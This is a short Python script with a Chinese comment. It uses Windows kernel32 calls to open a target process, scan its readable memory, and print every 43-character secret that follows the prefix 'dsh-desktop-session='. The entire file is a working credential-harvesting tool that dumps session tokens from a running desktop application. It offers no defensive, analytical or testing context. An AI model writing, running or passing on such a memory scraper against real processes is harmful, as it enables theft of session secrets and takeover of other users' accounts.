# 在进程内存中找 "dsh-desktop-session=" 前缀，提取后面的 43 字符 secret
import ctypes, ctypes.wintypes as wt, sys
pid = int(sys.argv[1])
k32 = ctypes.WinDLL('kernel32', use_last_error=True)
PROCESS_VM_READ = 0x0010; PROCESS_QUERY_INFORMATION = 0x0400; MEM_COMMIT = 0x1000
class MBI(ctypes.Structure):
    _fields_=[("BaseAddress",ctypes.c_void_p),("AllocationBase",ctypes.c_void_p),("AllocationProtect",wt.DWORD),("RegionSize",ctypes.c_size_t),("State",wt.DWORD),("Protect",wt.DWORD),("Type",wt.DWORD)]
k32.OpenProcess.restype=wt.HANDLE; k32.OpenProcess.argtypes=[wt.DWORD,wt.BOOL,wt.DWORD]
k32.VirtualQueryEx.restype=ctypes.c_size_t; k32.VirtualQueryEx.argtypes=[wt.HANDLE,ctypes.c_void_p,ctypes.POINTER(MBI),ctypes.c_size_t]
k32.ReadProcessMemory.restype=wt.BOOL; k32.ReadProcessMemory.argtypes=[wt.HANDLE,ctypes.c_void_p,ctypes.c_void_p,ctypes.c_size_t,ctypes.POINTER(ctypes.c_size_t)]
k32.CloseHandle.argtypes=[wt.HANDLE]
h=k32.OpenProcess(PROCESS_VM_READ|PROCESS_QUERY_INFORMATION,False,pid)
if not h: print("OpenProcess failed"); sys.exit(1)
needle=b"dsh-desktop-session="; found=set(); addr=0; mbi=MBI(); scanned=0
while scanned < 2*1024*1024*1024:
    ret=k32.VirtualQueryEx(h,ctypes.c_void_p(addr),ctypes.byref(mbi),ctypes.sizeof(mbi))
    if ret==0: break
    base=mbi.BaseAddress or 0; size=mbi.RegionSize
    if size==0: break
    if mbi.State==MEM_COMMIT and (mbi.Protect & 0xEE) and not (mbi.Protect & 0x100):
        buf=ctypes.create_string_buffer(size); read=ctypes.c_size_t(0)
        if k32.ReadProcessMemory(h,ctypes.c_void_p(base),buf,size,ctypes.byref(read)):
            data=buf.raw[:read.value]; idx=0
            while True:
                i=data.find(needle,idx)
                if i<0: break
                seg=data[i+len(needle):i+len(needle)+43]
                try:
                    s=seg.decode('ascii')
                    if len(s)==43 and all(c.isalnum() or c in '-_' for c in s): found.add(s)
                except: pass
                idx=i+1
            scanned+=read.value
    addr=base+size
k32.CloseHandle(h)
for s in found: print("SECRET:",s)
print("scanned:",scanned,"hits:",len(found))
